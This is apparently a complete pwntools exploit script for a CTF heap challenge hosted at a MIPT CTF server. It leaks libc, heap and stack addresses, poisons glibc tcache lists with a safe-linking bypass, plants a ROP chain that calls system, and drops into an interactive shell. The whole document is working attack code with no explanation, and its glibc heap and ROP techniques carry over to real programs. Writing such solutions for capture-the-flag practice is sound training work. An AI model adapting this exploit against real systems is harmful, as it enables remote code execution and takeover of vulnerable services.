#!/usr/bin/env python3

from pwn import *

tube.sla=tube.sendlineafter;tube.sl=tube.sendline;tube.sa=tube.sendafter;tube.ru=tube.recvuntil;tube.rl=tube.recvline

rhost = 'pwn.miptctf.ru'
rport = 45004

binary = './chall'
elf = context.binary = ELF(binary)
gl = ELF('./libc.so.6')


env = {"LD_LIBRARY_PATH": "."}

if args.REMOTE:
 io = remote(rhost, rport)
elif args.GDB:
 io = gdb.debug(binary, env=env)
else:
 io = process(binary, env=env)

def alloc(size):
 io.send(b'\01')
 io.send(p32(size))
 return u8(io.recv(1))

def realloc(size):
 io.send(b'\02')
 io.send(p32(size))
 return u8(io.recv(1))

def read():
 io.send(b'\03')
 return u8(io.recv(1)), io.recv(1024)

def write(data):
 io.send(b'\04')
 io.send(data)
 return u8(io.recv(1))

def delete():
 io.send(b'\05')
 return u8(io.recv(1))

alloc(0x500)
realloc(0x600)
delete()
alloc(0x500)

libc = u64(read()[1][:8]) - 0x203b20
print(hex(libc))
io.recv(1024)

delete()

alloc(0x40)
delete()

alloc(0x30)
delete()

alloc(0x100)
delete()

alloc(0x38)
write(b'\1'*0x30+p64(0x410))
realloc(0x30)

delete()
alloc(0x20)
delete()
alloc(0x100)
delete()
alloc(0x400)
heap = u64(read()[1][264:264+8]) << 12
print(hex(heap))
delete()
alloc(0x100)
realloc(0x100)
delete()
alloc(0x400)
p = b'\0'*0x100+p64(0x31)+p64(0x41)*2+b'\0'*0x18+p64(0x111)+p64(1)*2 + b'\0'*0xf8+p64(0x111)+p64( (heap+0x10) ^ (heap >> 12))*2+b'\0'*0xf8+p64(0x111) 
write(p + b'a'*(0x400-len(p)))
delete()
alloc(0x100)
realloc(0x100)

p = p64(0)*2+p64(0x001000000000000)+p64(1)+b'\0'*(0x10*13)+p64(libc+0x203b20-0x10) + p64(libc+0x203ab0)
write(p + b'\0'*(0x100-len(p)))
delete()

alloc(0x280-1)
p = p64(0)*2+p64(0x001000000000000)+p16(1)*(4*10)+p16(1)*8+p64(0x00010001)+p64(0)*50+p64(libc+0x2044a0)+p64(libc+0x204150)+p64(libc+0x203de0)+p64(libc+0x203a70) +p64(libc+0x2036f0)+p64(libc+0x2036f0)*7+p64(libc+0x2032f0)
write(p + b'\0'*(0x280-1-len(p)))

delete()
(alloc(0x400))
write(b'\0'*0x20+b'\0'*(0x400-0x30) +p64(0x400)+p64(0))
# stack = u64(read()[1][0x10:0x18])
# print(hex(stack))
print(realloc(0x380-1))
write(b'\0'*0x370+p64(0x400)+b'a'*7)

print(realloc(0x370-1))
write(b'\0'*0x360+p64(0x400)+b'a'*7)

print(realloc(0x360-1))
# delete()
print(realloc(0x350-1))
write(b'\0'*0x340+p64(0x400)+b'a'*7)

# print(hex(stack))
# # delete()

delete()
print(alloc(0x340-1))
stack = u64(read()[1][35*0x10+8:35*0x10+0x10]) - 0x150
delete()
alloc(0x280-1)
p = p64(0)*2+p64(libc+0x000000000010f78b)+p64(libc+0x1cb42f)+p64(libc+0x000000000002882f)+p64(libc+gl.sym.system)+p16(1)*(4*7)+p16(1)*8+p64(0x00010001)+p64(0)*50+p64(stack-0x18)+p64(libc+0x204150)+p64(libc+0x203de0)+p64(libc+0x203a70) +p64(libc+0x2036f0)+p64(libc+0x2036f0)*7+p64(libc+0x2032f0)
write(p + b'\0'*(0x280-1-len(p)))

print(realloc(0x340-1))
io.interactive()
